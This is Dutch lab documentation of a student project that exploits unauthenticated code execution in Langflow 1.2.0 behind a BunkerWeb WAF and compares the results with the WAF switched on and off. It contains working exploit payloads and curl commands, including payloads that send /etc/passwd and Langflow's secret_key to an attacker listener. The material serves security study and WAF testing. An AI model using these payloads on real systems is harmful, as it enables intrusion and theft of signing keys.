# Langflow CVE-2026-0770 met BunkerWeb als WAF: volledige labo-documentatie

Persoon 1 (technische opzet, exploit en WAF-test). Dit document is de basis voor het verslag van persoon 2 en het demo-script van persoon 3. Het beschrijft wat we doen, in welke volgorde, wat elk stuk code doet, en waarom het zo werkt.

Keuzes en alternatieven staan apart in `KEUZES.md`.

---

## 1. Samenvatting in een oogopslag

1. We draaien de kwetsbare Langflow 1.2.0 in een Docker-container op de **victim** (Ubuntu-server, `172.16.120.128`), zonder poort naar buiten.
2. We zetten BunkerWeb 1.6.8 ervoor als reverse proxy en WAF. Alleen BunkerWeb is bereikbaar, op `172.16.120.128:8080`.
3. De **aanvaller** (Kali, `172.16.120.136`) stuurt een Python-payload in JSON naar `/api/v1/validate/code`. Die payload gaat eerst langs BunkerWeb.
4. Langflow voert de payload uit. Het bewijs van uitvoering is een bestand met de uitvoer van `id`.
5. De payload stuurt daarna data terug naar een listener op Kali. Dat is de exfiltratie.
6. We testen twee keer: met de WAF uit (ModSecurity en CRS uit, doorgelaten, 200) en met de WAF aan (geblokkeerd, 403).

Wat we wel en niet bewijzen:
- Wel: de kwetsbaarheid is aanwezig in deze versie, de exploit werkt via de proxy zonder login, data verlaat de server richting de aanvaller, en de standaard WAF-regels blokkeren de geteste payloads.
- Niet: dat BunkerWeb alle varianten van deze aanval tegenhoudt, dat we de exacte fixversie kennen, en dat deze opstelling op een echte productieomgeving lijkt.

---

## 2. Opstelling

### 2.1 Architectuur

```
  AANVALLER (Kali, 172.16.120.136)
  |
  |  [A] Recon, Initial Access, Execution: HTTP POST
  |      naar 172.16.120.128:8080 (victim, Ubuntu), Host: lab.local
  v
+---------------------------------+        Docker-netwerk bw-services
| bunkerweb-lab                   |        subnet 10.20.30.0/24
| BunkerWeb all-in-one 1.6.8      |        (op de victim)
| Nginx + ModSecurity + OWASP CRS |  [B] reverse proxy naar langflow:7860
+---------------------------------+ -----------------------------+
                                                                |
                                                                v
                                    +-------------------------------------+
                                    | langflow-lab                        |
                                    | Langflow 1.2.0 (kwetsbaar)          |
                                    | geen gepubliceerde poort            |
                                    | uitgaand verkeer via Docker-NAT     |
                                    +-------------------------------------+
                                                                |
  [C] Exfiltratie: de RCE stuurt POST naar                      |
      http://172.16.120.136:9000/upload  <----------------------+
                                |
                                v
  AANVALLER (Kali, 0.0.0.0:9000)
  exfil/listener.py, bewaart de ontvangen body in exfil/ontvangen/
```

De pijlen komen overeen met de code en de compose:
- `[A]` is de enige ingang van buitenaf. In de compose publiceert alleen BunkerWeb een poort (`8080:8080`).
- `[B]` staat in de compose als `lab.local_REVERSE_PROXY_HOST: "http://langflow:7860"`.
- `[C]` staat in de payload als `http://172.16.120.136:9000/upload`. De container bereikt Kali via de NAT van Docker op de victim. Voor de listener komt het verkeer dus van `172.16.120.128`.

### 2.2 Wat draait en waar

| Onderdeel | Image of bestand | Machine en netwerk | Bereikbaar op | Rol |
|---|---|---|---|---|
| `bunkerweb-lab` | `bunkerity/bunkerweb-all-in-one:1.6.8` | victim, `bw-services` | `172.16.120.128:8080` | WAF en reverse proxy |
| `langflow-lab` | `langflowai/langflow:1.2.0` | victim, `bw-services` | geen gepubliceerde poort | Kwetsbare applicatie |
| Listener | `exfil/listener.py` (Python 3) | Kali | `172.16.120.136:9000` | Ontvanger van de exfiltratie |
| Compose | `docker-compose.yml` | victim, map `~/langflow` | n.v.t. | Beschrijft de containers en het netwerk |

Werkmappen:
- **Victim (Ubuntu):** `~/langflow`, met daarin `docker-compose.yml`.
- **Kali:** `~/LangflowLab`, met daarin `payloads/` en `exfil/`. De curl-commando's gebruiken relatieve paden, dus voer ze uit vanuit `~/LangflowLab`.

### 2.3 Versies

| Component | Versie | Hoe vastgesteld |
|---|---|---|
| Langflow | 1.2.0 | `GET /api/v1/version` via de proxy geeft `{"version":"1.2.0",...}` |
| BunkerWeb | 1.6.8 | Image-tag in de compose |
| OWASP CRS | 4.23.0 | Staat in de WAF-logs (`OWASP_CRS/4.23.0`) |
| Docker (victim) | zie `docker --version` | Docker Engine op de Ubuntu-server |
| Python (listener) | Python 3 van Kali | `python3 --version` |

---

## 3. Bestanden in de repo en wat ze doen

| Bestand | Wat het is | Wanneer je het gebruikt |
|---|---|---|
| `docker-compose.yml` | Beschrijft de services, het netwerk en de poorten | Op de victim, bij `docker compose up` |
| `exfil/listener.py` | Kleine HTTP-server op Kali die POST-data opslaat | Voor de exfiltratiestap |
| `exfil/ontvangen/` | Map met alles wat de listener ontvangen heeft | Als bewijs |
| `payloads/uitvoering.json` | Payload die `id` uitvoert en het resultaat in een bestand zet | Voor fase Execution |
| `payloads/exfiltratie.json` | Payload die neptestdata naar de listener stuurt | Voor fase Exfiltration (neptestdata) |
| `payloads/exfiltratie-passwd.json` | Payload die het bestaande `/etc/passwd` van de container naar de listener stuurt | Voor fase Exfiltration (bestaand systeembestand) |
| `payloads/exfiltratie-serverdata.json` | Payload die het echte serverbestand `secret_key` naar de listener stuurt | Voor fase Exfiltration (echte serverdata, het sterkste bewijs) |
| `caddy/Caddyfile` | TLS-eindpunt voor de HTTPS-test zonder WAF | Alleen voor sectie 11 |
| `PAYLOADS-UITLEG.md` | Korte uitleg per payload: code, flow en MITRE-fase | Voor het verslag en de demo |
| `KEUZES.md` | Waarom we deze CVE, opstelling en aanpak kozen | Voor het verslag |
| `DOCUMENTATIE.md` | Dit bestand | Voor de hele uitleg |

In `exfil/` staan ook logbestanden (`listener.log`, `listener2.log`) met de output van eerdere listener-runs.

---

## 4. Volgorde van uitvoering (reproduceerbaar)

> Opstelling: **victim** = Ubuntu (`172.16.120.128`), draait de Docker-stack. **Aanvaller** = Kali (`172.16.120.136`), draait de listener en stuurt de aanvallen. Elk blok is gemarkeerd met waar je het uitvoert.

Voer deze stappen uit in deze volgorde. Elke stap heeft een verwacht resultaat, zodat je weet of het goed ging.

**Stap 1: Docker draait. [op de victim]**
```bash
docker info --format "{{.ServerVersion}}"
```
Verwacht: een versienummer. Zo niet, start de Docker-service met `sudo systemctl start docker`.

**Stap 2: de listener starten (aparte terminal, laat hem open staan). [op Kali]**
```bash
cd ~/LangflowLab/exfil
python3 listener.py
```
Verwacht: de terminal blijft wachten. De listener luistert op `0.0.0.0:9000` en ontvangt dus verbindingen van de victim.

**Stap 3: de stack starten. [op de victim]** In `docker-compose.yml` staan `USE_MODSECURITY` en `USE_MODSECURITY_CRS` standaard op `"no"`: de WAF staat uit.
```bash
cd ~/langflow
docker compose up -d
```
Verwacht: de containers `bunkerweb-lab` en `langflow-lab` staan op `Started`.

**Stap 4: wachten tot BunkerWeb klaar is (reconnaissance). [op Kali]** Zolang de config genereert, geeft BunkerWeb een wachtpagina met de titel "Generating..." en HTTP 200. Dat is niet echt. Controleer daarom op de inhoud, niet alleen op de statuscode.
```bash
cd ~/LangflowLab
curl -sS -m 10 -H "Host: lab.local" http://172.16.120.128:8080/api/v1/version
```
Verwacht: `{"version":"1.2.0","main_version":"1.2.0","package":"Langflow"}`. Als je "Generating" ziet, wacht 10 seconden en probeer opnieuw. Krijg je `Connection timed out`, zie sectie 9 (Docker-bridge zonder IPv4).

**Stap 5: Langflow-versie vastleggen (reconnaissance).** Dat is stap 4 hierboven. Het resultaat is het bewijs voor de fase Reconnaissance.

**Stap 6: uitvoering met de WAF uit. [op Kali]**
```bash
cd ~/LangflowLab
curl -sS -m 90 -o /dev/null -w "%{http_code}\n" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://172.16.120.128:8080/api/v1/validate/code --data-binary "@payloads/uitvoering.json"
```
Controleer het bewijs. **[op de victim]**
```bash
docker exec langflow-lab sh -c "cat /tmp/bewijs.txt"
```
Verwacht: `200` en `uid=1000(user) gid=0(root) groups=0(root)`.

**Stap 7: exfiltratie met de WAF uit. [op Kali]** Eerst de neptestdata, dan een bestaand systeembestand.
```bash
cd ~/LangflowLab
curl -sS -m 90 -o /dev/null -w "%{http_code}\n" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://172.16.120.128:8080/api/v1/validate/code --data-binary "@payloads/exfiltratie.json"
curl -sS -m 90 -o /dev/null -w "%{http_code}\n" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://172.16.120.128:8080/api/v1/validate/code --data-binary "@payloads/exfiltratie-passwd.json"
ls -lt exfil/ontvangen/
```
Verwacht: twee keer `200`. In de listener-terminal verschijnen twee regels `ontvangen <N> bytes van 172.16.120.128`: 16 bytes voor `NEP-TESTDATA-001` en ruim 900 bytes voor `/etc/passwd`. Het nieuwste bestand in `exfil/ontvangen/` bevat het `/etc/passwd` van de container (laatste regel `user:x:1000:0::/app/data:/bin/sh`).

**Stap 8: de WAF aanzetten. [op de victim]** Ruim eerst het bewijs van stap 6 en 7 op, zodat je zeker weet dat een nieuw bestand van de volgende test komt:
```bash
docker exec langflow-lab sh -c "rm -f /tmp/bewijs.txt /tmp/dummy.txt"
```
Zet in `~/langflow/docker-compose.yml` bij `bunkerweb` zowel `USE_MODSECURITY` als `USE_MODSECURITY_CRS` op `"yes"`, en maak de container opnieuw aan:
```bash
cd ~/langflow
docker compose up -d bunkerweb
```
Wacht daarna opnieuw op de versie-response uit stap 4.

**Stap 9: dezelfde aanvallen met de WAF aan. [op Kali]**
```bash
cd ~/LangflowLab
curl -sS -m 90 -o /dev/null -w "%{http_code}\n" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://172.16.120.128:8080/api/v1/validate/code --data-binary "@payloads/uitvoering.json"
curl -sS -m 90 -o /dev/null -w "%{http_code}\n" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://172.16.120.128:8080/api/v1/validate/code --data-binary "@payloads/exfiltratie-passwd.json"
```
Verwacht: twee keer `403`, en de listener ontvangt niets. Controleer **[op de victim]** dat `docker exec langflow-lab sh -c "cat /tmp/bewijs.txt"` een fout geeft. Welke CRS-regels afgingen, zie je met het logcommando in sectie 7.2.

**Stap 10: opruimen.** Zie sectie 13.

---

## 5. Het aanvalsplan per MITRE-fase

De fases volgen de opdracht. Per fase: doel, wat we sturen, wat er in de container gebeurt, en het bewijs.

### 5.1 Reconnaissance

- **Doel:** vaststellen of de doelapplicatie bereikbaar is en welke versie draait.
- **Wat we sturen:** `GET /api/v1/version` via BunkerWeb, vanaf Kali.
- **Wat er gebeurt:** BunkerWeb verwerkt de GET-request (geen body, dus de WAF-regels voor JSON-bodies doen niets). Nginx stuurt de request door naar `langflow:7860`. Langflow geeft zijn eigen versie terug.
- **Bewijs:** `{"version":"1.2.0",...}`.
- **Beperking:** dit is een versie-check, geen zoektocht naar andere endpoints. Dat hebben we niet gedaan.

### 5.2 Resource Development

- **Doel:** de payload voorbereiden.
- **Wat we maken:** JSON-bestanden in `payloads/`, elk met één veld `code`. Die staan in sectie 6.
- **Wat we aanpasten:** de standaard payloads uit de bronnen gebruikten `os.popen` op moduleniveau, en een reverse shell. Dat werkt niet in deze versie (zie 6.4), en een reverse shell is niet nodig voor het bewijs. We hebben de payload daarom aangepast naar een decorator, met een bestand als bewijs. In de exfiltratie-payloads staat het IP van Kali (`172.16.120.136`) als bestemming.
- **Bewijs:** de bestanden zelf, en de tests die laten zien dat ze werken.

### 5.3 Initial Access

- **Doel:** code kunnen uitvoeren op de server, zonder login, via de openbare ingang.
- **Wat we sturen:** de payload `uitvoering.json` als POST naar `/api/v1/validate/code` via BunkerWeb.
- **Wat er gebeurt:**
  1. BunkerWeb ontvangt de request op `172.16.120.128:8080`.
  2. Met de WAF aan inspecteert ModSecurity de body (JSON wordt geparsed, het veld `code` wordt `ARGS:json.code`).
  3. Als de CRS-regels een score halen van 5 of meer, geeft BunkerWeb een 403 en stopt de request.
  4. Anders stuurt Nginx de request door naar Langflow.
- **Bewijs:** met de WAF aan: 403, en geen bestand. Met de WAF uit: 200, en het bestand bestaat.

### 5.4 Execution

- **Doel:** aantonen dat de server de code daadwerkelijk uitvoert.
- **Wat er gebeurt:** de decorator-regel roept `exec` aan met de string `import os;os.system('id > /tmp/bewijs.txt')`. Het commando `id` schrijft zijn uitvoer naar `/tmp/bewijs.txt`.
- **Bewijs:** `docker exec langflow-lab cat /tmp/bewijs.txt` op de victim geeft `uid=1000(user) gid=0(root) groups=0(root)`.
- **Waarom root-groep:** de container draait als gebruiker `user` (uid 1000) die lid is van de groep `root` (gid 0). Dat is een gegeven van de image, niet iets wat wij hebben ingesteld.

### 5.5 Exfiltration

- **Doel:** aantonen dat data uit de server naar de aanvaller kan.
- **Waarom Python:** de container heeft geen `curl` of `wget`. Python heeft `urllib` standaard.
- **Route:** de container stuurt een HTTP POST naar `http://172.16.120.136:9000/upload`. Docker vertaalt het bronadres naar dat van de victim, dus de listener ziet `172.16.120.128`.

**Neptestdata (`exfiltratie.json`).** De payload maakt `/tmp/dummy.txt` aan met de tekst `NEP-TESTDATA-001`, leest het bestand terug, en stuurt de inhoud naar de listener. Bewijs: de listener ontvangt 16 bytes met `NEP-TESTDATA-001`. Dit bewijst alleen dat de payload iets kan versturen; de data is door ons gemaakt.

**Bestaand systeembestand (`exfiltratie-passwd.json`).** De payload maakt niets aan. Hij leest het bestaande `/etc/passwd` van de container en stuurt de bytes naar de listener.
- Wat erin staat: één regel per account (`naam:x:uid:gid:info:homemap:shell`). Er staan geen wachtwoorden of hashes in; die staan in `/etc/shadow`, en dat kan de payload niet lezen omdat hij als `user` (uid 1000) draait.
- Wat de aanvaller wel leert: welke accounts er zijn, welke een shell hebben, dat `user` in groep 0 zit, en dat de appdata in `/app/data` staat.
- Het is het bestand van de **container**, niet van de Ubuntu-host. Dat zie je aan de laatste regel, `user:x:1000:0::/app/data:/bin/sh`.
- Bewijs: het ontvangen bestand in `exfil/ontvangen/` op Kali (in deze opstelling getest: `ontvangen-20261207-153528.txt`).

**Echte serverdata (`exfiltratie-serverdata.json`, de sterkste variant).** We exfiltreren ook een geheim dat Langflow zelf aanmaakt:
- Bestand: `/app/data/.cache/langflow/secret_key`, 43 bytes. Langflow maakt dit bestand zelf aan als het nog niet bestaat (`services/settings/auth.py`, functie `get_secret_key`). De inhoud is de waarde van `SECRET_KEY`. Die wordt gebruikt om JWT-tokens te ondertekenen en te controleren (`services/auth/utils.py`, regels 105 tot 205) en om de Fernet-sleutel af te leiden waarmee API-sleutels versleuteld worden (regel 365 tot 367).
- Waarom dit zwaar weegt: wie deze sleutel heeft, kan geldige tokens maken. Dat is een impact die verder gaat dan het lezen van een bestand. Dat tokens vervalsen testen we niet. Het is buiten de scope van de opdracht en het is niet nodig om de impact aan te tonen.
- Bewijs: de SHA-256 van het bestand op de server is gelijk aan de SHA-256 van het ontvangen bestand (zie sectie 10).
- De waarde van het geheim staat bewust niet in dit document. Alleen de hash. Het is een labsleutel, maar behandel hem zoals een echt geheim.

### 5.6 Het BunkerWeb-resultaat (punt 7 van de opdracht)

| Stap | WAF aan | WAF uit |
|---|---|---|
| Uitvoering (5.4) | 403, geen bestand | 200, `id` uitgevoerd |
| Exfiltratie, neptestdata (5.5) | 403, niets ontvangen | 200, `NEP-TESTDATA-001` ontvangen |
| Exfiltratie, `/etc/passwd` (5.5) | 403, niets ontvangen | 200, `/etc/passwd` van de container ontvangen |
| Exfiltratie, echte serverdata (5.5) | 403, niets ontvangen | 200, 43 bytes ontvangen, SHA-256 gelijk aan de server |

De regels die afgingen bij de geblokkeerde requests staan in sectie 7.2.

---

## 6. Hoe de code werkt

Deze sectie beschrijft precies wat de code doet. Alles is gecontroleerd tegen de broncode van Langflow 1.2.0 in de container, bestand `langflow/utils/validate.py`, en tegen het bestand `langflow/api/v1/validate.py`.

### 6.1 Het endpoint

`langflow/api/v1/validate.py` definieert:

```python
@router.post("/code", status_code=200)
async def post_validate_code(code: Code) -> CodeValidationResponse:
    try:
        errors = validate_code(code.code)
        return CodeValidationResponse(
            imports=errors.get("imports", {}),
            function=errors.get("function", {}),
        )
    except Exception as e:
        ...
```

Wat dit betekent:
- `POST /api/v1/validate/code` ontvangt een JSON-body. FastAPI zet die om naar het model `Code`.
- Het model `Code` heeft één veld: `code: str`. Andere JSON-velden worden genegeerd. Daarom doet `exec_globals` in onze payloads niets. We hebben dat veld eerst wel meegestuurd, maar hebben het weggehaald omdat het misleidend was.
- Er is geen authenticatie. De route heeft geen dependency die een login of token controleert.
- De functie `validate_code(code.code)` doet het echte werk. De uitkomst gaat terug als JSON met de velden `imports` en `function`.

### 6.2 De validator, stap voor stap

`langflow/utils/validate.py`, functie `validate_code(code)`:

**Stap A: parsen.** `tree = ast.parse(code)` maakt van de tekst een boomstructuur (AST) van Python-statements. Dit voert nog niets uit. Als de syntaxis fout is, wordt de fout teruggegeven en stopt het.

**Stap B: imports.** De validator loopt over `tree.body` (de statements op moduleniveau). Voor elk `ast.Import` roept hij `importlib.import_module(...)` aan. Dat laadt het module. Dat gebeurt dus echt. Een niet-bestaand module geeft een foutmelding in `imports`.

**Stap C: functiedefinities.** Dit is de kwetsbare stap. Voor elk statement dat een `ast.FunctionDef` is:
```python
code_obj = compile(ast.Module(body=[node], type_ignores=[]), "<string>", "exec")
try:
    exec(code_obj)
except Exception as e:
    errors["function"]["errors"].append(str(e))
```
- `node` is de volledige functiedefinitie, inclusief alle decorators.
- `compile` maakt er bytecode van.
- `exec(code_obj)` voert die bytecode uit, **zonder eigen globals**. Dat betekent dat de code draait in de globals van de module `validate.py` zelf.
- Elke fout wordt opgevangen en in de response teruggegeven. Daarom zien we een foutmelding in plaats van een 500.

**Wat niet wordt uitgevoerd:** alle andere statements op moduleniveau (bijvoorbeeld `x = os.popen("id")`) worden nooit uitgevoerd. Alleen `Import` en `FunctionDef` worden aangeraakt. Dat verklaart waarom onze eerste payload faalde.

### 6.3 Waarom de decorator de code uitvoert

Python voert een decorator uit op het moment dat de `def` wordt uitgevoerd. In onze payload:

```python
@exec("import os;os.system('id > /tmp/bewijs.txt')")
def f(): pass
```

Dit gebeurt in deze volgorde:
1. `ast.parse` maakt van dit een `FunctionDef` met de naam `f`, en de decorator is de expressie `exec("...")`.
2. De validator compileert die `FunctionDef` en voert hem uit met `exec(code_obj)`.
3. Bij het uitvoeren van de `def` wordt eerst de decorator-expressie geëvalueerd. Dat is een aanroep van de ingebouwde `exec` met onze string.
4. De string `import os;os.system('id > /tmp/bewijs.txt')` wordt uitgevoerd. `os.system` schrijft de uitvoer van `id` naar het bestand.
5. `exec` geeft `None` terug. Python probeert dan `None(f)` aan te roepen, omdat `None` de decorator is.
6. Dat geeft `TypeError: 'NoneType' object is not callable`. Dat is precies de foutmelding die we zien. De validator vangt die op en zet hem in de response.

Het bewijs staat dus in het bestand, en de foutmelding in de response is een bijproduct.

### 6.4 Waarom `os.popen` op moduleniveau niet werkte

Een payload zoals `import os\nresult = os.popen("id").read()` heeft `result = ...` als statement op moduleniveau. Zoals in 6.2 staat, voert de validator dat statement nooit uit. Alleen de decorator van een functie wordt uitgevoerd. Vandaar de keuze voor een decorator.

### 6.5 Het uitvoer-payload

```json
{"code":"@exec(\"import os;os.system('id > /tmp/bewijs.txt')\")\ndef f(): pass"}
```

Na JSON-decoding is de code:
```
@exec("import os;os.system('id > /tmp/bewijs.txt')")
def f(): pass
```

### 6.6 De exfiltratie-payloads

Neptestdata (`exfiltratie.json`):
```json
{"code":"@exec(\"import urllib.request as u;open('/tmp/dummy.txt','w').write('NEP-TESTDATA-001');u.urlopen(u.Request('http://172.16.120.136:9000/upload', data=open('/tmp/dummy.txt','rb').read(), method='POST'))\")\ndef f(): pass"}
```

Na JSON-decoding is de string in de decorator:
```python
import urllib.request as u
open('/tmp/dummy.txt','w').write('NEP-TESTDATA-001')
u.urlopen(u.Request('http://172.16.120.136:9000/upload',
                    data=open('/tmp/dummy.txt','rb').read(),
                    method='POST'))
```
Wat elke regel doet:
- Regel 1: laadt de HTTP-client van de standaardbibliotheek.
- Regel 2: schrijft de neptestdata naar een bestand in de container.
- Regel 3: leest het bestand terug en stuurt het als body van een POST naar de listener op Kali.

Bestaand bestand (`exfiltratie-passwd.json`, en op dezelfde manier `exfiltratie-serverdata.json` met een ander pad):
```json
{"code":"@exec(\"import urllib.request as u;d=open('/etc/passwd','rb').read();u.urlopen(u.Request('http://172.16.120.136:9000/upload', data=d, method='POST'))\")\ndef f(): pass"}
```
Hier maakt de payload niets aan: `open(...).read()` leest een bestand dat al op de server staat, en `urlopen` stuurt de bytes ongewijzigd naar Kali.

`urlopen` heeft geen timeout. Als Kali niet bereikbaar is, blijft Langflow wachten, en geeft BunkerWeb na ongeveer 60 seconden een `504`. Daarom gebruiken de curl-commando's `-m 90`.

### 6.7 De listener (`exfil/listener.py`)

Kern van het script:
- `HTTPServer(("0.0.0.0", 9000), Handler)`: luistert op alle interfaces van Kali, zodat de victim hem kan bereiken. Draai hem alleen in het afgeschermde labonetwerk.
- `do_POST`: leest de `Content-Length`-header, leest de body, schrijft die naar `exfil/ontvangen/ontvangen-<tijdstempel>.txt`, print een regel naar de terminal, en antwoordt met 200.
- `log_message` is leeggemaakt, zodat de standaard-logregels van de server niet de terminal vullen.

Wat je ziet als het werkt: een regel `ontvangen <N> bytes van 172.16.120.128 -> ...`. Het IP is dat van de victim, omdat Docker het uitgaande verkeer van de container via NAT over de netwerkkaart van de Ubuntu-server stuurt.

---

## 7. Resultaten

### 7.1 Getest en bevestigd

In de huidige opstelling (Kali naar Ubuntu):

| Test | Route | WAF | HTTP | Resultaat |
|---|---|---|---|---|
| Versie-endpoint | BunkerWeb | uit | 200 | `{"version":"1.2.0",...}` |
| Exfiltratie `/etc/passwd` | BunkerWeb | uit | 200 | `/etc/passwd` van de container ontvangen op Kali |
| Exfiltratie `/etc/passwd` | BunkerWeb | aan | 403 | Geblokkeerd, niets ontvangen; CRS-regels in 7.2 |

In de eerste opstelling (stack, listener en aanval op één Windows-host, listener bereikt via `host.docker.internal`) met dezelfde payloads:

| Test | Route | CRS | HTTP | Resultaat |
|---|---|---|---|---|
| Versie-endpoint | BunkerWeb | aan | 200 | `{"version":"1.2.0",...}` |
| Uitvoering (controle) | Direct in netwerk | n.v.t. | 200 | `uid=1000(user) gid=0(root)` in `/tmp/bewijs.txt` |
| Uitvoering | BunkerWeb | aan | 403 | Geblokkeerd, geen bestand |
| Uitvoering | BunkerWeb | uit | 200 | `uid=1000(user) gid=0(root)` |
| Exfiltratie (controle) | Direct in netwerk | n.v.t. | 200 | Listener ontvangt 16 bytes |
| Exfiltratie | BunkerWeb | aan | 403 | Geblokkeerd, geen dummy-bestand |
| Exfiltratie | BunkerWeb | uit | 200 | Dummy aangemaakt, `NEP-TESTDATA-001` ontvangen |
| Exfiltratie echte serverdata | BunkerWeb | aan | 403 | Geblokkeerd, niets ontvangen |
| Exfiltratie echte serverdata | BunkerWeb | uit | 200 | 43 bytes ontvangen, SHA-256 gelijk aan `secret_key` op de server |

De payloads zijn dezelfde, alleen het bestemmings-IP is veranderd (van `host.docker.internal` naar `172.16.120.136`). Ze zijn de definitieve versies zonder `exec_globals`.

### 7.2 WAF-regels die afgingen

Uit de logs van de geblokkeerde requests. Met dit commando tel je **[op de victim]** welke CRS-regels zijn afgegaan:

```bash
docker logs bunkerweb-lab 2>&1 | grep -oE 'id "[0-9]+"' | sort | uniq -c
```

Resultaat na twee geblokkeerde requests met `exfiltratie-passwd.json` (WAF aan):

```
      2 id "930120"
      2 id "932160"
      2 id "932235"
      2 id "933160"
      1 id "949110"
```

| Regel-ID | Naam | Wat het detecteert |
|---|---|---|
| `930120` | OS File Access Attempt | Toegang tot bekende systeembestanden, hier de tekst `/etc/passwd` |
| `932160` | Remote Command Execution: Unix Shell Code Found | Unix-paden en shellcode; `/etc/passwd` staat in die lijst |
| `932235` | Remote Command Execution: Unix Command Injection | Woorden die Unix-commando's zijn, waarschijnlijk `import` (ImageMagick-commando) |
| `933160` | PHP Injection Attack, High-Risk PHP Function Call Found | Functies zoals `exec`, `popen` of `system` in de body |
| `949110` | Inbound Anomaly Score Exceeded (totaal 5) | De drempel. Pas als de totaalscore 5 haalt, wordt de request geblokkeerd |

Lees dit zo: de CRS-regels geven punten. Ze blokkeren niet elk afzonderlijk. Bij 5 punten of meer blokkeert BunkerWeb. Vier regels gingen af, dus de score lag ruim boven de drempel.

Let op: geen van deze regels herkent Python-code als Python. De payload wordt gevangen omdat `exec(` op een PHP-functie lijkt, `import` op een Unix-commando, en `/etc/passwd` op een bekend systeembestand. Dat de WAF deze payloads blokkeert, bewijst dus niet dat de aanval zelf onmogelijk is (zie 7.3).

### 7.3 Wat dit NIET bewijst

- Dat BunkerWeb ook varianten van deze aanval tegenhoudt. We hebben alleen de payloads uit `payloads/` getest.
- Dat CRS-bypasses niet bestaan. We hebben niet gezocht naar obfuscatie of alternatieve functies.
- Welke versie de fix bevat. De bronnen geven 1.7.4 of 1.10.1 op, en die kunnen we niet bevestigen. Wat we wel bewijzen: 1.2.0 is kwetsbaar.

### 7.4 Dubbele regels in de listener

In de CRS-uit-test in de eerste opstelling heeft de listener soms twee keer 16 bytes ontvangen. Dat komt doordat de wachtloop in een eerdere test de payload al een keer had verstuurd. Het is geen dubbele exfiltratie in de aanval, maar een gevolg van de test. In het verslag noemen we dat niet als dubbel.

---

## 8. Waarom deze aanpak

Korte samenvatting. De uitgebreide afwegingen staan in `KEUZES.md`.

- **Aanval via BunkerWeb:** de opdracht vraagt om BunkerWeb voor de applicatie. Een aanval die er omheen gaat, bewijst niets over de WAF.
- **Twee keer testen (WAF aan en uit):** dan is het verschil echt de WAF en niet iets anders. De enige variabelen die wijzigen zijn `USE_MODSECURITY` en `USE_MODSECURITY_CRS`.
- **Bewijs als bestand, niet als statuscode:** een 200 kan ook een wachtpagina zijn, of een fout die de applicatie opvangt. Een bestand bewijst dat de code echt draait.
- **Decorator als payload:** dat is de enige route die in deze versie een uitvoer geeft. Dat staat in de broncode (6.2 en 6.3).
- **Neptestdata naast echte bestanden:** de neptestdata (`NEP-TESTDATA-001`) toont de route aan zonder echte gegevens. `/etc/passwd` en `secret_key` tonen aan dat we bestaande data van de server halen.
- **Aanvaller op een aparte VM (Kali):** de aanvaller staat buiten de opstelling, op een andere machine. Zo bewijst de exfiltratie echt dat data het slachtoffer verlaat.
- **Vast subnet:** Docker had geen vrije adresruimte meer. Het vaste subnet voorkomt dat de aanmaak faalt.
- **All-in-one BunkerWeb:** één container, minder configuratie. De opdracht zegt zelf dat dat de eenvoudigste keuze is.

---

## 9. Bekende beperkingen

- De fixversie van CVE-2026-0770 is niet bevestigd. Bronnen zeggen 1.7.4 of 1.10.1. De NVD-pagina kon ik niet lezen omdat hij via JavaScript wordt geladen.
- De CVSS 9.8 komt uit meerdere secundaire bronnen en uit de ZDI-advisory. Die is niet rechtstreeks in NVD gecontroleerd.
- Er is maar één Langflow-versie getest (1.2.0).
- Er is maar één WAF-configuratie getest (BunkerWeb 1.6.8 met CRS 4.23.0, standaard instellingen, paranoia-niveau 1).
- De listener draait alleen zolang het Python-proces op Kali actief is. Na een herstart van Kali moet je hem opnieuw starten.
- Kali en de victim krijgen hun IP via DHCP (`dynamic`). Verandert een IP, dan moeten de curl-commando's en de payloads worden aangepast.
- **Docker-bridge zonder IPv4.** Op de victim verloor de bridge van `bw-services` een keer zijn IPv4-adres (`10.20.30.1`). Ping naar de victim werkte, maar curl naar poort 8080 gaf `Connection timed out`, en de aanval-curl gaf `000`. Controleer met `ip -4 a | grep 10.20.30`. Oplossing **[op de victim]**: `sudo systemctl restart docker`, dan `cd ~/langflow && docker compose up -d --force-recreate`.
- De onderwijsafspraak is nog niet bevestigd door de docent. Vooral of een container-opstelling van een CVE-versie als lab mag gelden.

---

## 10. Bewijs met echte serverdata (hash-vergelijking)

Dit is de controle die laat zien dat de exfiltratie echt is. Met de WAF uit, en na het versturen van `payloads/exfiltratie-serverdata.json` via de proxy:

**[op de victim]** hash op de server:
```bash
docker exec langflow-lab sh -c "sha256sum /app/data/.cache/langflow/secret_key"
```

**[op Kali]** hash van het nieuwste ontvangen bestand:
```bash
cd ~/LangflowLab
sha256sum "exfil/ontvangen/$(ls -t exfil/ontvangen | head -1)"
```

Verwacht: de twee hashes zijn gelijk. In de eerste opstelling waren ze gelijk: `faea026db5b2b8674763571dd220593c6f2d61cc33c642a2424c4f7e1fe0d193`, 43 bytes. Op de Ubuntu-victim maakt Langflow een eigen sleutel aan, dus daar is de hash anders. Het gaat erom dat beide hashes van dezelfde test gelijk zijn.

## 11. HTTPS-variant: aanval over TLS, zonder BunkerWeb

Vraag: werkt de aanval ook als de aanvaller via HTTPS praat? Antwoord: ja, dat is getest in de eerste opstelling. Deze test gaat bewust om BunkerWeb heen, zodat we zeker weten dat de kwetsbaarheid zelf over TLS bereikbaar is.

**Opzet:** Caddy 2 staat als TLS-eindpunt voor Langflow. Caddy stuurt door naar `langflow:7860` binnen het Docker-netwerk.

- `caddy/Caddyfile`:
  ```
  localhost:443 {
  	tls internal
  	reverse_proxy langflow:7860
  }
  ```
  `tls internal` laat Caddy een eigen (zelf-ondertekend) certificaat maken voor `localhost`.
- De service `caddy` in `docker-compose.yml` staat in het profiel `https`. Hij start dus niet vanzelf. Gestart publiceert hij poort `8443` op de victim.

**Starten [op de victim]:**
```bash
cd ~/langflow
docker compose --profile https up -d
```

**Testen [op Kali]:**
```bash
cd ~/LangflowLab
curl -sk --resolve localhost:8443:172.16.120.128 https://localhost:8443/api/v1/version
curl -sk -o /dev/null -w "%{http_code}\n" --resolve localhost:8443:172.16.120.128 -H "Content-Type: application/json" -X POST https://localhost:8443/api/v1/validate/code --data-binary "@payloads/uitvoering.json"
```
En **[op de victim]**: `docker exec langflow-lab sh -c "cat /tmp/bewijs.txt"`.

Verwacht: versie `1.2.0`, dan `200`, en `uid=1000(user) gid=0(root) groups=0(root)`.

**Resultaat (getest in de eerste opstelling):**
